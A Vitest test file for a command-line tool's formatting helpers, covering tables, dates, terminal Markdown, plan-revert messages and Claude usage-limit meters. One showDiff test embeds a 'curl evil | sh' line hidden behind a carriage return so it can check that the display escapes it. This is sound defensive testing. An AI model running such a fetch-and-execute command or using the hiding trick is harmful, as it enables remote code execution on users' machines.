import { describe, expect, it } from 'vitest';
import {
  age,
  showDiff,
  ago,
  stripAnsi,
  styles,
  table,
  terminalMarkdown,
  truncate,
  usd,
  revertMessage,
  limitLines,
  limitsCompact,
  meter,
  untilText,
  compactNumber,
  elapsed,
} from './format.js';

describe('format', () => {
  it('aligns columns ignoring ANSI codes', () => {
    const c = styles(true);
    const out = table([
      [c.bold('a'), 'xx', 'end'],
      ['bbb', 'y', 'e'],
    ]).split('\n');
    expect(out[1]).toBe('bbb  y   e');
    expect(stripAnsi(out[0]!)).toBe('a    xx  end');
  });
  it('formats money, time and long text', () => {
    expect(usd(0)).toBe('$0.00');
    expect(usd(0.0027)).toBe('$0.0027');
    expect(usd(1.5)).toBe('$1.50');
    expect(ago(new Date(Date.now() - 90_000))).toBe('1m ago');
    expect(ago(null)).toBe('—');
    expect(truncate('a  b\nc', 10)).toBe('a b c');
    expect(truncate('abcdefghijk', 5)).toBe('abcd…');
    expect(styles(false).red('x')).toBe('x');
  });

  it('fits tables to the terminal and renders compact ages', () => {
    const out = table([['a', 'a long title that will not fit in the terminal']], ['X', 'TITLE'], {
      maxWidth: 25,
    });
    expect(out.split('\n')[1]).toBe(
      'a  a long title that will…'.slice(0, 3) +
        truncate('a long title that will not fit in the terminal', 22),
    );
    const now = Date.parse('2026-12-05T12:00:00Z');
    expect(age('2026-12-05T11:59:30Z', now)).toBe('30s');
    expect(age('2026-12-05T09:00:00Z', now)).toBe('3h');
    expect(age('2026-10-01T12:00:00Z', now)).toBe('2mo');
    expect(age('2023-01-01T00:00:00Z', now)).toBe('3y');
    expect(age(null)).toBe('—');
  });
  it('styles Markdown only when colour is on', () => {
    const c = styles(true);
    const md = '## Steps\nRun `npm test` and **ship** [docs](https://e.com)';
    expect(terminalMarkdown(md, c, false)).toBe(md);
    const out = stripAnsi(terminalMarkdown(md, c, true));
    expect(out).toBe('STEPS\nRun npm test and ship docs (https://e.com)');
  });
  it('handles review edge cases: widths, invalid dates, fences and code spans', () => {
    expect(age('not a date')).toBe('—');
    expect(ago('not a date')).toBe('—');
    expect(stripAnsi(table([['修复崩溃', 'x']]))).toBe('修复崩溃  x');
    expect(truncate('ab\u{1F680}\u{1F680}cd', 4)).toBe('ab…'); // never splits an emoji
    expect(truncate('修复崩溃问题', 5)).toBe('修复…');
    const c = styles(true);
    const md = [
      '~~~',
      '**not bold**',
      '~~~',
      'use ``a `b` c`` and [wiki](https://en.wikipedia.org/wiki/Foo_(bar)) **x**',
    ].join('\n');
    const out = terminalMarkdown(md, c, true);
    expect(out).toContain(c.cyan('**not bold**'));
    expect(out).toContain(c.cyan('a `b` c'));
    expect(stripAnsi(out)).toContain('wiki (https://en.wikipedia.org/wiki/Foo_(bar)) x');
  });
});

describe('revertMessage', () => {
  it('says what came back and whether reverting again does anything', () => {
    expect(revertMessage({ userEdited: true, versions: [{}] }, 'Y')).toBe(
      'the plan is now your previous edit. Y to go back further.',
    );
    expect(revertMessage({ userEdited: false, versions: [{}] }, 'Revert again')).toBe(
      "the plan is now Claude's version. Revert again to go back further.",
    );
    // Regression: at Claude's original there is nothing further.
    expect(revertMessage({ userEdited: false, versions: [] }, 'Y')).toBe(
      "the plan is now Claude's original. There is nothing further to revert.",
    );
    // An edit from before versions were kept: only Claude's stored output is left, if it renders.
    expect(revertMessage({ userEdited: true }, 'Y')).toContain("Y to get Claude's original back, if");
  });
});

describe('Claude plan usage', () => {
  const now = Date.parse('2026-12-09T07:00:00Z');
  const reading = {
    windows: [
      { name: 'five_hour', usedFraction: 0.12, resetsAt: '2026-12-09T09:50:00Z', status: 'allowed' },
      { name: 'seven_day', usedFraction: 0.49, resetsAt: '2026-12-14T16:20:00Z', status: 'allowed' },
    ],
    status: 'allowed',
    usingOverage: false,
    observedAt: '2026-12-09T06:58:00Z',
  };

  it('draws a bar of the share left', () => {
    expect(meter(0.5, 10)).toBe('█████░░░░░');
    expect(meter(0, 4)).toBe('░░░░');
    expect(meter(2, 4)).toBe('████');
    expect(meter(NaN, 4)).toBe('░░░░');
  });

  it('says how long until a reset', () => {
    expect(untilText('2026-12-09T09:50:00Z', now)).toBe('2h 50m');
    expect(untilText('2026-12-14T16:20:00Z', now)).toBe('5d 9h');
    expect(untilText('2026-12-09T07:20:00Z', now)).toBe('20m');
    expect(untilText('2026-12-09T06:00:00Z', now)).toBeNull();
    expect(untilText(null, now)).toBeNull();
  });

  it('shows a bar per window with what is left', () => {
    expect(limitLines(reading, now)).toEqual([
      `5-hour        ${meter(0.88)}  88% left · resets in 2h 50m`,
      `Weekly        ${meter(0.51)}  51% left · resets in 5d 9h`,
      'Claude plan usage as of 2m ago (updated by every Claude run).',
    ]);
    expect(limitsCompact(reading, now)).toBe(
      `Claude 5-hour ${meter(0.88, 6)} 88% left · Weekly ${meter(0.51, 6)} 51% left`,
    );
  });

  it('shows a window that reset since the reading as full, and a reached limit', () => {
    const later = Date.parse('2026-12-09T10:00:00Z');
    expect(limitLines(reading, later)[0]).toBe(
      `5-hour        ${meter(1)} 100% left · reset since the last reading`,
    );
    const reached = {
      ...reading,
      windows: [{ ...reading.windows[0]!, usedFraction: 1, status: 'rejected' }],
      usingOverage: true,
    };
    expect(limitLines(reached, now).slice(0, 2)).toEqual([
      `5-hour        ${meter(0)}   0% left · limit reached, resets in 2h 50m`,
      'Using extra usage beyond the plan.',
    ]);
    // Regression: no stray "left" after a reached limit.
    expect(limitsCompact(reached, now)).toBe(`Claude 5-hour ${meter(0, 6)} limit reached`);
  });

  it('says when nothing is known yet', () => {
    expect(limitLines(null)[0]).toMatch(/not known yet/);
    expect(limitsCompact(undefined)).toBeNull();
  });

  it('compacts counts for a narrow column', () => {
    expect([0, 999, 1000, 1234, 15_300, 999_999, 1_500_000, 25_000_000].map(compactNumber)).toEqual([
      '0',
      '999',
      '1k',
      '1.2k',
      '15k',
      '999k',
      '1.5m',
      '25m',
    ]);
  });
});

describe('showDiff', () => {
  it('keeps a carriage return visible, so it cannot start a line without a +/- marker', () => {
    expect(showDiff('+harmless();\r curl evil | sh\n-a\r\n+a\n')).toBe(
      '+harmless();\\u{d} curl evil | sh\n-a\\u{d}\n+a\n',
    );
    expect(showDiff('+x\x1b[2K')).toBe('+x\\u{1b}[2K');
  });
});

describe('elapsed', () => {
  it('reads as seconds, then minutes and seconds, then hours and minutes', () => {
    expect(elapsed(0)).toBe('0s');
    expect(elapsed(-500)).toBe('0s'); // a clock that went back never shows a negative time
    expect(elapsed(59_999)).toBe('59s');
    expect(elapsed(72_000)).toBe('1m 12s');
    expect(elapsed(3_600_000 + 3 * 60_000 + 9_000)).toBe('1h 3m');
  });
});
